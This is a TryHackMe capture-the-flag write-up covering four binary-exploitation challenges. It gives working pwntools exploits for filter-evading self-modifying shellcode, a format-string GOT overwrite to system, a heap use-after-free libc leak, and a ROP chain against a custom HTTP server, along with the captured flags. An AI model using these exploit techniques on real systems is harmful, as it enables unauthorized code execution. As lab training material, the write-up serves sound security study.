---
tags:
  - CTF
  - TryHackMe
  - writeup
  - binary-exploitation
  - shellcode
  - self-modifying-code
  - format-string
  - got-overwrite
  - heap
  - use-after-free
  - rop
  - buffer-overflow
  - stack-overflow
  - ssrf
difficulty: Hard
platform: TryHackMe
date: 2026-05-01
status: Pwned ✅
flags:
  TryExecMe2: THM{TryExecMe-reveng3-with-no-s1sc4lls-nic3}
  NotSpecified2: THM{f0rm4t-str1ng-n0t-sp3cified-ag4in}
  TryANote: THM{l3arning-h3ap-1nt3rn4ls-with-the-b3ar}
  SlowServer: THM{ab4d-w3b-s3rv3r-g00d-rop-my-fr1end}
---

# TryPwnMe Two — TryHackMe

---

## Summary

TryPwnMe Two is a four-challenge binary exploitation room covering shellcode crafting, format string attacks, heap exploitation, and ROP chain construction. TryExecMe2 requires self-modifying shellcode to bypass a syscall instruction filter. NotSpecified2 uses a format string vulnerability to overwrite GOT entries and redirect `printf` to `system`. TryANote exploits a use-after-free in a heap note manager to leak libc via the unsorted bin and call a win function. SlowServer is a custom HTTP server requiring a multi-stage attack: format string leak for PIE/stack addresses, then a POST path buffer overflow with a ROP chain to read the flag file, complicated by overlapping memcpy that destroys the source buffer.

---

## Flags

| Challenge | Flag |
|-----------|------|
| TryExecMe2 | `THM{TryExecMe-reveng3-with-no-s1sc4lls-nic3}` |
| NotSpecified2 | `THM{f0rm4t-str1ng-n0t-sp3cified-ag4in}` |
| TryANote | `THM{l3arning-h3ap-1nt3rn4ls-with-the-b3ar}` |
| SlowServer | `THM{ab4d-w3b-s3rv3r-g00d-rop-my-fr1end}` |

---
---

# Challenge 1: TryExecMe2

## Binary Analysis

```
Architecture: x86-64
RELRO:        Full RELRO
Stack:        No canary
NX:           NX enabled
PIE:          PIE enabled
```

The binary reads up to 128 bytes of user input into an RWX mmap region at `0xcafe0000` (mmap with prot=7 = RWX). A `forbidden` function scans the shellcode for three byte pairs before execution:

| Bytes | Instruction | Status |
|-------|------------|--------|
| `0x0f 0x05` | `syscall` | Blocked |
| `0x0f 0x34` | `sysenter` | Blocked |
| `0xcd 0x80` | `int 0x80` | Blocked |

If any forbidden pair is found, the program exits. Otherwise, execution jumps to the shellcode via `call *rdx`.

---

## Exploit: Self-Modifying Shellcode

Since the mmap region is RWX, the shellcode can write the `syscall` opcode (`0x0f 0x05`) to itself at runtime, after the filter check has passed. The key is writing each byte SEPARATELY to avoid the forbidden pair appearing in the instruction encoding:

```nasm
; Stage 1: Set up execve("/bin/sh", NULL, NULL) registers
xor rsi, rsi          ; rsi = 0 (argv)
push rsi              ; push null terminator
mov rdi, 0x68732f6e69622f   ; "/bin/sh"
push rdi
mov rdi, rsp          ; rdi -> "/bin/sh"
xor rdx, rdx          ; rdx = 0 (envp)
push 59
pop rax               ; rax = 59 (execve)

; Stage 2: Self-modify - write syscall opcode to the nop sled
mov rbx, 0xcafe0000 + <nop_offset>
mov byte ptr [rbx], 0x0f      ; first byte of syscall
mov byte ptr [rbx+1], 0x05    ; second byte of syscall

; Stage 3: Two nops that get patched to syscall
nop
nop    ; <- these become 0x0f 0x05 (syscall) at runtime
```

Writing each byte with `mov byte [rbx], imm8` produces opcodes `c6 03 0f` and `c6 43 01 05`. Neither contains the forbidden `0x0f 0x05` pair because `0xc6` sits between them in the instruction stream.

```python
from pwn import *
context.arch = 'amd64'
BASE = 0xcafe0000

setup = asm('''
    xor rsi, rsi; push rsi
    mov rdi, 0x68732f6e69622f; push rdi
    mov rdi, rsp; xor rdx, rdx
    push 59; pop rax
''')

nop_offset = len(setup) + 17  # 10 (movabs) + 3 (mov byte) + 4 (mov byte)
mod = asm(f'''
    mov rbx, {BASE + nop_offset}
    mov byte ptr [rbx], 0x0f
    mov byte ptr [rbx+1], 0x05
''')

shellcode = setup + mod + b'\x90\x90'  # nops get patched to syscall
# Total: 43 bytes

r = remote('<IP>', 5002)
r.recvuntil(b'execute it:')
r.sendline(shellcode)
r.recvuntil(b'Spell...')
r.interactive()
```

```bash
$ cat flag.txt
THM{TryExecMe-reveng3-with-no-s1sc4lls-nic3}
```

> [!tip] **Self-Modifying Code Bypasses Static Filters**
> When shellcode is loaded into an RWX region, any static scan of the payload can be defeated by constructing the forbidden bytes at runtime. Write each byte of the target instruction separately so the forbidden pair never appears in the encoded instructions.

---

## Attack Chain

```
Input shellcode (43 bytes) → forbidden() scans for 0f05/0f34/cd80
→ No matches found (bytes written separately)
→ Execution jumps to 0xcafe0000
→ Registers set up for execve
→ mov byte [nop1], 0x0f; mov byte [nop2], 0x05
→ NOP sled patched to syscall at runtime
→ execve("/bin/sh", NULL, NULL) → shell
```

---
---

# Challenge 2: NotSpecified2

## Binary Analysis

```
Architecture: x86-64
RELRO:        Partial RELRO     ← GOT is writable!
Stack:        No canary
NX:           NX enabled
PIE:          No PIE (0x3fe000) ← fixed addresses
```

The binary reads a username, passes it directly to `printf(buf)` (format string vulnerability), then calls `exit()`. The libc and ld-linux are provided.

---

## Exploit: GOT Overwrite Chain

The attack requires four passes through the format string vulnerability, achieved by first overwriting `exit@GOT` to loop back to `main`.

**Pass 1: Create a loop** by overwriting `exit@GOT` with `main`'s address:

```python
payload1 = fmtstr_payload(6, {e.got['exit']: e.symbols['main']}, write_size='short')
```

**Pass 2: Leak libc** via `%3$p`, which contains a return address at offset `0x114a37` from libc base (inside `__read`'s syscall return):

```python
r.sendline(b'LEAK:%3$p:END')
libc_base = leak - 0x114a37
system = libc_base + libc.symbols['system']
```

**Pass 3: Overwrite `printf@GOT` with `system`:**

```python
payload3 = fmtstr_payload(6, {e.got['printf']: system}, write_size='short')
```

**Pass 4: Trigger shell.** When the program calls `printf(buf)`, it now calls `system(buf)`:

```python
r.sendline(b'/bin/sh')
# printf("/bin/sh") -> system("/bin/sh") -> shell!
```

```bash
$ cat flag.txt
THM{f0rm4t-str1ng-n0t-sp3cified-ag4in}
```

> [!tip] **GOT Overwrite Chain Pattern**
> When a binary calls `exit()` after the format string, overwrite `exit@GOT → main` first to create a loop. Then use subsequent passes to leak libc and overwrite `printf@GOT → system`. Finally send "/bin/sh" as input.

> [!note] **Partial RELRO + No PIE = Easy Targets**
> With Partial RELRO, the GOT is writable. With No PIE, GOT addresses are fixed and known. This combination makes GOT overwrite attacks straightforward since no leaks are needed for the write targets.

---

## Attack Chain

```
Pass 1: fmtstr_payload → exit@GOT = main (creates loop)
Pass 2: %3$p → leak libc address → compute system()
Pass 3: fmtstr_payload → printf@GOT = system
Pass 4: send "/bin/sh" → printf("/bin/sh") → system("/bin/sh") → shell
```

---
---

# Challenge 3: TryANote

## Binary Analysis

```
Architecture: x86-64
RELRO:        Full RELRO
Stack:        Canary found
NX:           NX enabled
PIE:          PIE enabled
Libc:         Provided (libc + ld)
```

A note manager with create, show, update, delete, and a `win` function. The `win` function reads a function pointer from a chunk and calls it with a user-supplied argument.

Key vulnerability: `delete` frees the chunk but does NOT null the pointer in the `chunks[]` array, creating a use-after-free.

---

## Exploit: UAF Heap Leak + Win Function

**Step 1: Leak libc via unsorted bin.** Create a chunk larger than 0x408 bytes (bypasses tcache), free it, then read the dangling pointer. The freed chunk's `fd` and `bk` point to `main_arena+96`:

```python
create(0x500, b'A' * 8)    # chunk 0 (unsorted bin size)
create(0x20, b'B' * 8)     # chunk 1 (guard prevents consolidation)
delete(0)                   # free → unsorted bin
leak = u64(show(0)[:6].ljust(8, b'\x00'))  # UAF read
libc_base = leak - 0x219ce0  # main_arena+96 offset
```

**Step 2: Write `system` address via UAF update:**

```python
system = libc_base + libc.symbols['system']
update(0, p64(system))  # write system addr to freed chunk
```

**Step 3: Call win function.** Win reads `*chunks[0]` as a function pointer and calls it with a `%lu` argument. Pass the address of "/bin/sh" in libc:

```python
binsh = libc_base + next(libc.search(b'/bin/sh'))
r.sendline(b'5')         # win
r.sendline(b'0')         # index
r.sendline(str(binsh).encode())  # argument
# win() calls system(binsh) → shell
```

```bash
$ cat flag.txt
THM{l3arning-h3ap-1nt3rn4ls-with-the-b3ar}
```

> [!warning] **Guard Chunks Prevent Top Chunk Consolidation**
> When freeing a chunk into the unsorted bin, always allocate a small guard chunk between it and the top chunk. Without the guard, the freed chunk merges with the top chunk and doesn't enter the unsorted bin, preventing the libc leak.

> [!tip] **Unsorted Bin fd/bk = main_arena+96**
> A single chunk in the unsorted bin has its fd and bk both pointing to `main_arena+96`. This is at a fixed offset from libc base. The offset varies by libc version; for this libc it's `0x219ce0`.

---

## Attack Chain

```
create(0x500) → chunk 0 (too large for tcache)
create(0x20)  → chunk 1 (guard)
delete(0)     → unsorted bin, fd/bk = main_arena+96
show(0)       → UAF read → leak libc base
update(0)     → UAF write → system address in chunk
win(0, binsh) → *chunks[0](arg) → system("/bin/sh") → shell
```

---
---

# Challenge 4: SlowServer

## Binary Analysis

```
Architecture: x86-64
RELRO:        Full RELRO
Stack:        Canary (present but NOT in vulnerable function)
NX:           NX enabled
PIE:          PIE enabled
```

A custom single-threaded HTTP server (no fork) with three handlers: GET (serves index.html), POST (processes form data), and DEBUG (diagnostic endpoint). The `__security_Check` function contains intentionally placed ROP gadgets.

### Vulnerabilities

1. **Format string in DEBUG handler:** `sprintf(response, path)` where path is user-controlled
2. **Buffer overflow in POST handler:** `memcpy(rbp-0x10, path, 0x400)` copies 1024 bytes into a 16-byte buffer

### ROP Gadgets (in `__security_Check`)

| Offset | Gadget |
|--------|--------|
| `0x180b` | `pop rax; ret` |
| `0x180d` | `pop rdx; pop r12; ret` |
| `0x1811` | `pop rsi; ret` |
| `0x1813` | `syscall; ret` |
| `0x1816` | `pop rdi; xor rdi, rbp; ret` |
| `0x181c` | `pop rbp; ret` |

---

## Exploit Development

### Stage 1: PIE and Stack Leak via DEBUG Format String

The DEBUG handler passes the URL path directly to `sprintf` as the format string. `%1$p` leaks `rdx` (the path pointer into main's `req_buf`), and `%3$p` leaks `r8` which points to the `"Error"` string in rodata at offset `0x2080`:

```python
r.send(b'DEBUG /%1$p.%3$p HTTP/1.1\r\n\r\n')
# Parse: stack_leak = %1$p, pie_base = %3$p - 0x2080
```

> [!warning] **Verify PIE Leak Offset Carefully**
> The `%3$p` leak pointed to rodata offset `0x2080`, not ELF header offset `0x0080`. Both have lower 12 bits = `0x080`. Using the wrong offset (off by `0x2000`) causes all ROP gadgets to point into rodata instead of code. Verify by cross-referencing with known rodata strings.

### Stage 2: Handling strtok Delimiter Corruption

The server parses HTTP requests with `strtok(buf, " \t\r\n")`. The delimiters include `0x09` (tab), `0x0a` (LF), `0x0d` (CR), and `0x20` (space). strtok REPLACES the first delimiter it finds with `\0`, corrupting our payload.

Critical finding: `pop rdx; pop r12` at offset `0x180d` always has `0x0d` (CR) as its lowest byte. However, strtok stops scanning at the first `\0` in the payload, which occurs at byte 30 (the high bytes of the first ROP gadget address). Since `0x0d` appears AFTER byte 30, strtok never reaches it.

The only bytes strtok actually scans are 0-29 of the payload (padding + first 6 bytes of `pop rbp` address). The ASLR-dependent bytes of this first address must not contain `{0x09, 0x0a, 0x0d, 0x20}`. If they do, the server is crashed and restarted to get a new ASLR base:

```python
first_gadget = p64(pie_base + POP_RBP)
for i in range(6):
    b = first_gadget[i]
    if b == 0x00: break    # strtok stops at null, safe
    if b in BAD_BYTES:
        # Crash server, retry with new ASLR base
        break
```

### Stage 3: The Overlapping memcpy Problem

This was the hardest bug to find. `handle_post_request` does:

```c
memcpy(rbp_hpp - 0x10, path, 0x400);
```

The destination (`rbp_hpp - 0x10`) is on handle_post_request's stack frame. The source (`path`) points into main's `req_buf`. Due to the nested call chain (main → handle_request → handle_post_request), the memcpy destination **overlaps** with the source:

```
Higher addresses
┌─────────────────┐
│  main's req_buf │ ← source (path points here)
│  (0x440 bytes)  │
├─────────────────┤
│  main's ret addr│
├─────────────────┤
│  handle_request │
│  stack frame    │
├─────────────────┤
│  h_r's ret addr │
├─────────────────┤
│  handle_post_   │
│  request frame  │
│  buf @ rbp-0x10 │ ← destination (0x400 bytes upward!)
└─────────────────┘
Lower addresses
```

The 0x400-byte memcpy writes upward from `rbp_hpp - 0x10` into main's `req_buf`, destroying the original payload data at the source. However, the COPY at the destination is correct (forward memcpy reads ahead of writes).

**Solution:** Reference the memcpy DESTINATION address, not the source. The destination is at `stack_leak - 0x66` (verified via memory dump):

```python
# WRONG: payload_base = stack_leak - 1  (source, gets destroyed)
# RIGHT: payload_base = stack_leak - 0x66  (destination, intact)
flag_addr = payload_base + flag_string_offset
```

### Stage 4: POST Body Requirement

handle_request reads the POST body before calling handle_post_request:

```c
char *body = malloc(0x400);
read(client_fd, body, 0x400);       // blocks without body data!
handle_post_request(client_fd, path);
```

Without sending body data, `read()` blocks forever and the overflow never triggers. The exploit must send body data in the same packet:

```python
r.send(b'POST ' + payload + b' HTTP/1.1\r\n\r\n' + b'A' * 0x400)
```

### Final ROP Chain

```python
rop = p64(pop_rbp) + p64(0)  # rbp=0 for xor trick

# open("flag.txt", O_RDONLY)
rop += p64(pop_rdi_xor) + p64(flag_addr)  # rdi = flag_addr ^ 0
rop += p64(pop_rsi) + p64(0)
rop += p64(pop_rax) + p64(2)              # sys_open
rop += p64(syscall_ret)

# read(5, flag_addr, 200)
rop += p64(pop_rdi_xor) + p64(5)          # opened file fd
rop += p64(pop_rsi) + p64(flag_addr)
rop += p64(pop_rdx_r12) + p64(200) + p64(0)
rop += p64(pop_rax) + p64(0)              # sys_read
rop += p64(syscall_ret)

# write(4, flag_addr, 200)
rop += p64(pop_rdi_xor) + p64(4)          # client socket fd
rop += p64(pop_rsi) + p64(flag_addr)
rop += p64(pop_rdx_r12) + p64(200) + p64(0)
rop += p64(pop_rax) + p64(1)              # sys_write
rop += p64(syscall_ret)

rop += b'flag.txt\x00\x00\x00\x00\x00\x00\x00\x00'
```

```bash
THM{ab4d-w3b-s3rv3r-g00d-rop-my-fr1end}
```

> [!important] **Overlapping memcpy Destroys Source Data**
> When a buffer overflow's memcpy destination overlaps with the source buffer (due to nested stack frames), the source is corrupted. Always reference the DESTINATION address for string pointers in the ROP chain, not the source. Verify with a memory dump to find the correct offset.

> [!tip] **The pop rdi; xor rdi, rbp Gadget**
> This gadget computes `rdi = popped_value ^ rbp`. Set `rbp = 0` first (via `pop rbp; ret`) so the xor is a no-op: `rdi = value ^ 0 = value`. Every subsequent use of this gadget works correctly as long as no other gadget modifies rbp.

> [!note] **Single-Threaded Server = Same ASLR Base**
> Without fork(), all connections are handled by the same process. ASLR is per-exec, not per-connection. A leak from one connection is valid for the next. Crashing the server forces a restart with a new ASLR base.

---

## Attack Chain

```
Connection 1 (DEBUG): sprintf(buf, path) → %1$p leaks stack, %3$p leaks PIE
→ PIE base = leak - 0x2080 (rodata "Error" string)
→ Check first gadget for strtok bad bytes (retry if needed)

Connection 2 (POST): path overflow via memcpy(rbp-0x10, path, 0x400)
→ 24 bytes padding + ROP chain in path
→ Body data (0x400 bytes) satisfies handle_request's read()
→ memcpy copies payload to stack (destination overlaps source!)
→ leave;ret → ROP chain executes
→ open("flag.txt") + read(fd, buf, 200) + write(4, buf, 200)
→ Flag sent to client socket
```

---
---

## Key Concepts

**Self-Modifying Shellcode**

When shellcode runs in an RWX region and a filter scans for specific byte patterns, the filter can be bypassed by constructing the forbidden bytes at runtime. The approach: write each byte of the target instruction separately using `mov byte [addr], imm8` instructions. The individual write instructions don't contain the forbidden pair because other opcode bytes (like `0xc6`) separate the dangerous values. After the writes complete, execution falls through to the patched bytes.

**Format String GOT Overwrite**

When `printf` is called with user-controlled input as the format string (instead of a fixed format), `%n` writes allow arbitrary memory writes. With Partial RELRO, GOT entries are writable. The classic chain: overwrite `exit@GOT` with `main` (for looping), leak libc with `%p`, then overwrite `printf@GOT` with `system`. The next `printf(user_input)` becomes `system(user_input)`, giving a shell when the input is "/bin/sh".

**Heap Use-After-Free with Unsorted Bin Leak**

When a heap chunk larger than the tcache threshold (0x408 on glibc 2.35) is freed, it goes to the unsorted bin. The chunk's `fd` and `bk` pointers are set to `main_arena+96`, a known offset from libc base. If the program doesn't null the pointer after free (UAF), reading the freed chunk leaks libc. Writing to the freed chunk allows controlled data placement for subsequent operations.

**Overlapping memcpy Source/Destination Corruption**

In deeply nested function calls, the destination of a large `memcpy` can extend upward into the caller's (or grandparent's) stack frame, overwriting the source data. A forward-copying memcpy still produces correct data at the destination (reads stay ahead of writes), but the source is destroyed. String pointers in ROP chains must reference the destination copy, not the original source. The offset between leak and destination can be calculated from stack frame sizes or verified empirically with a memory dump.

---

## Dead Ends

| Challenge | Approach | Why It Failed |
|-----------|----------|---------------|
| SlowServer | PIE offset 0x80 | r8 pointed to rodata at 0x2080, not headers at 0x80; gadgets were 0x2000 bytes off |
| SlowServer | String addresses from path_addr | memcpy overlaps source buffer, destroying original data; must use destination address |
| SlowServer | Sending POST without body | handle_request's read() blocks waiting for body data; overflow never triggers |
| SlowServer | dup2+execve shell | Shell started but /bin/sh address was wrong due to the memcpy overlap issue |
| NotSpecified2 | Direct login bypass | Login uses parameterized queries; format string is the only vector |

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `pwntools` | Exploit framework, shellcode assembly, ROP chain construction |
| `checksec` | Binary protection analysis |
| `objdump` | Disassembly and function analysis |
| `ROPgadget` | Gadget discovery |
| `readelf` | ELF structure analysis, LOAD segment mapping |
| `strings` | String extraction from binaries |
| `hexdump` | Memory dump analysis |

---

## Lessons Learned

1. **Verify PIE leak offsets against the binary's memory map.** Two addresses can share the same lower 12 bits but be in completely different segments (headers vs rodata vs code). Cross-reference leaks with `readelf -l` and `objdump -s` to confirm which segment the leaked address belongs to.

2. **Check for overlapping source/destination in buffer overflows.** When a function deep in the call stack does a large memcpy from a caller's buffer, the destination can extend back into the source. This is subtle because the data at the destination is correct, but any references to the source address will find corrupted data. A memory dump from the leaked address immediately reveals the issue.

3. **Map strtok's delimiter set before building payloads.** Custom parsers using strtok can corrupt payload bytes if any match the delimiter set. The delimiter string is in rodata at the address referenced by `lea` before the strtok call. Only bytes BEFORE the first natural null in the payload are at risk; everything after the first null is safe from strtok scanning.

4. **Single-byte writes bypass multi-byte filters.** Any static filter that scans for specific byte pairs or sequences can be defeated by constructing those bytes at runtime, one byte at a time. This applies to shellcode filters, WAF rules, and protocol parsers. The defense must either prevent execution entirely or scan the code after self-modification.

5. **POST handlers often require body data.** When reversing a web server binary, check if the POST handler reads body data from the socket before processing the path. Without body data, the `read()` call blocks and the vulnerable code path is never reached. Always send body data with POST exploits unless you've confirmed it's not needed.

---

*TryHackMe — TryPwnMe Two | Pwned*
